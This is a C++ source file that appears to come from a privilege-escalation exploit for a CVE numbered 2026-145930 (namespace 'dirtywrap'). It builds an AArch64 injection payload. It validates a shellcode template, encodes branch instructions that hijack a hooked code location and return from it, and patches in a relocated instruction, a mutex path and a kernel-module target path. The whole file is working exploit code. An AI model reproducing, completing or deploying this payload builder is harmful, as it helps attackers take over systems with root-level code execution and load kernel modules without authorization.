#include "session/backend/cve_2026_145930/init_payload_builder.hpp"

#include "session/backend/cve_2026_145930/elf64_aarch64.hpp"
#include "support/bytes.hpp"
#include "support/path.hpp"
#include "support/range.hpp"

#include <algorithm>
#include <array>
#include <cstring>
#include <limits>
#include <utility>

namespace lsprivilege::session::backend::dirtywrap {
    namespace {
        constexpr std::uint64_t kU64Max =
                std::numeric_limits<std::uint64_t>::max();
        constexpr std::uint64_t kInstructionLength = 4;

        using support::checked_add;
        using support::ranges_overlap;

        [[nodiscard]] std::expected<void, InitPayloadError> validate_path(
            std::string_view path,
            std::uint64_t capacity) noexcept {
            switch (support::validate_path(
                    path, static_cast<std::size_t>(capacity))) {
                case support::PathError::Ok:
                    return {};
                case support::PathError::Empty:
                    return std::unexpected(InitPayloadError::PathEmpty);
                case support::PathError::EmbeddedNul:
                    return std::unexpected(
                            InitPayloadError::PathEmbeddedNul);
                case support::PathError::TooLong:
                    return std::unexpected(InitPayloadError::PathTooLong);
            }
            return std::unexpected(InitPayloadError::PathTooLong);
        }
    } // namespace

    std::expected<BuiltInitPayload, InitPayloadError> build_init_payload(
        const InitPayloadBuildRequest &request) {
        const std::span<const std::byte> template_bytes =
                request.template_bytes;
        const std::uint64_t template_size =
                static_cast<std::uint64_t>(template_bytes.size());
        const InitPayloadTemplateMetadata &metadata = request.metadata;

        if (metadata.entry_offset > kU64Max - kInstructionLength) {
            return std::unexpected(InitPayloadError::EntryOverflow);
        }
        if ((metadata.entry_offset & 3ULL) != 0) {
            return std::unexpected(InitPayloadError::EntryUnaligned);
        }
        if (metadata.entry_offset > template_size ||
            template_size - metadata.entry_offset < kInstructionLength) {
            return std::unexpected(InitPayloadError::EntryOutOfRange);
        }

        auto check_path_field = [&](std::uint64_t offset,
                                    std::uint64_t capacity)
                -> std::expected<void, InitPayloadError> {
            if (offset > kU64Max - capacity) {
                return std::unexpected(
                        InitPayloadError::PathFieldOverflow);
            }
            if (offset > template_size ||
                capacity > template_size - offset) {
                return std::unexpected(
                        InitPayloadError::PathFieldOutOfRange);
            }
            return {};
        };
        if (const auto checked = check_path_field(
                    metadata.mutex_path_offset,
                    metadata.mutex_path_capacity);
            !checked.has_value()) {
            return std::unexpected(checked.error());
        }
        if (const auto checked = check_path_field(
                    metadata.ko_target_path_offset,
                    metadata.ko_target_path_capacity);
            !checked.has_value()) {
            return std::unexpected(checked.error());
        }

        auto check_slot = [&](std::uint64_t offset)
                -> std::expected<void, InitPayloadError> {
            if (offset > kU64Max - kInstructionLength) {
                return std::unexpected(
                        InitPayloadError::InstructionSlotOverflow);
            }
            if ((offset & 3ULL) != 0) {
                return std::unexpected(
                        InitPayloadError::InstructionSlotUnaligned);
            }
            if (offset > template_size ||
                template_size - offset < kInstructionLength) {
                return std::unexpected(
                        InitPayloadError::InstructionSlotOutOfRange);
            }
            return {};
        };
        if (const auto checked = check_slot(
                    metadata.relocated_instruction_offset);
            !checked.has_value()) {
            return std::unexpected(checked.error());
        }
        if (const auto checked =
                    check_slot(metadata.return_branch_offset);
            !checked.has_value()) {
            return std::unexpected(checked.error());
        }

        if (const auto validation =
                    validate_path(request.paths.mutex_path,
                                  metadata.mutex_path_capacity);
            !validation.has_value()) {
            return std::unexpected(validation.error());
        }
        if (const auto validation =
                    validate_path(request.paths.ko_target_path,
                                  metadata.ko_target_path_capacity);
            !validation.has_value()) {
            return std::unexpected(validation.error());
        }

        const std::uint64_t mutex_begin = metadata.mutex_path_offset;
        const std::uint64_t mutex_end =
                mutex_begin + metadata.mutex_path_capacity;
        const std::uint64_t ko_begin = metadata.ko_target_path_offset;
        const std::uint64_t ko_end =
                ko_begin + metadata.ko_target_path_capacity;
        if (ranges_overlap(mutex_begin, mutex_end, ko_begin, ko_end)) {
            return std::unexpected(InitPayloadError::PathFieldOverlap);
        }

        const std::uint64_t entry_begin = metadata.entry_offset;
        const std::uint64_t entry_end =
                entry_begin + kInstructionLength;
        const std::uint64_t relocated_begin =
                metadata.relocated_instruction_offset;
        const std::uint64_t relocated_end =
                relocated_begin + kInstructionLength;
        const std::uint64_t return_begin = metadata.return_branch_offset;
        const std::uint64_t return_end =
                return_begin + kInstructionLength;

        const std::array<std::pair<std::uint64_t, std::uint64_t>, 5>
                occupied{{ {entry_begin, entry_end},
                           {mutex_begin, mutex_end},
                           {ko_begin, ko_end},
                           {relocated_begin, relocated_end},
                           {return_begin, return_end} }};
        for (std::size_t left = 0; left < occupied.size(); ++left) {
            for (std::size_t right = left + 1; right < occupied.size();
                 ++right) {
                if (ranges_overlap(occupied[left].first,
                                   occupied[left].second,
                                   occupied[right].first,
                                   occupied[right].second)) {
                    return std::unexpected(
                            InitPayloadError::FieldOverlap);
                }
            }
        }

        std::uint64_t entry_vaddr = 0;
        std::uint64_t return_slot_vaddr = 0;
        std::uint64_t return_target_vaddr = 0;
        if (!checked_add(request.payload_vaddr, metadata.entry_offset,
                         entry_vaddr) ||
            !checked_add(request.payload_vaddr,
                         metadata.return_branch_offset,
                         return_slot_vaddr) ||
            !checked_add(request.hook_vaddr, kInstructionLength,
                         return_target_vaddr)) {
            return std::unexpected(InitPayloadError::AddressOverflow);
        }

        auto encode = [](std::uint64_t from_vaddr, std::uint64_t to_vaddr,
                         std::uint32_t &out) noexcept
                -> std::expected<void, InitPayloadError> {
            const std::expected<std::uint32_t, elf::ElfError> encoded =
                    elf::Elf64Image::encode_branch(from_vaddr, to_vaddr);
            if (!encoded.has_value()) {
                return std::unexpected(
                        encoded.error() == elf::ElfError::BranchUnaligned
                                ? InitPayloadError::BranchUnaligned
                                : InitPayloadError::BranchOutOfRange);
            }
            out = *encoded;
            return {};
        };

        std::uint32_t hook_branch = 0;
        if (const auto encoded =
                    encode(request.hook_vaddr, entry_vaddr, hook_branch);
            !encoded.has_value()) {
            return std::unexpected(encoded.error());
        }
        std::uint32_t return_branch = 0;
        if (const auto encoded =
                    encode(return_slot_vaddr, return_target_vaddr,
                           return_branch);
            !encoded.has_value()) {
            return std::unexpected(encoded.error());
        }

        BuiltInitPayload result;
        result.payload.assign(template_bytes.begin(), template_bytes.end());
        result.hook_branch = hook_branch;
        const std::span<std::byte> payload(result.payload.data(),
                                           result.payload.size());

        auto fill_path = [&](std::uint64_t offset,
                             std::uint64_t capacity,
                             std::string_view path) noexcept {
            std::byte *const field =
                    payload.data() + static_cast<std::size_t>(offset);
            std::fill_n(field, static_cast<std::size_t>(capacity),
                        std::byte{0});
            std::memcpy(field, path.data(), path.size());
        };
        fill_path(metadata.mutex_path_offset,
                  metadata.mutex_path_capacity,
                  request.paths.mutex_path);
        fill_path(metadata.ko_target_path_offset,
                  metadata.ko_target_path_capacity,
                  request.paths.ko_target_path);
        if (!support::write_le(
                    payload,
                    static_cast<std::size_t>(
                            metadata.relocated_instruction_offset),
                    request.relocated_instruction) ||
            !support::write_le(
                    payload,
                    static_cast<std::size_t>(metadata.return_branch_offset),
                    return_branch)) {
            return std::unexpected(
                    InitPayloadError::InstructionSlotOutOfRange);
        }
        return result;
    }
} // namespace lsprivilege::session::backend::dirtywrap
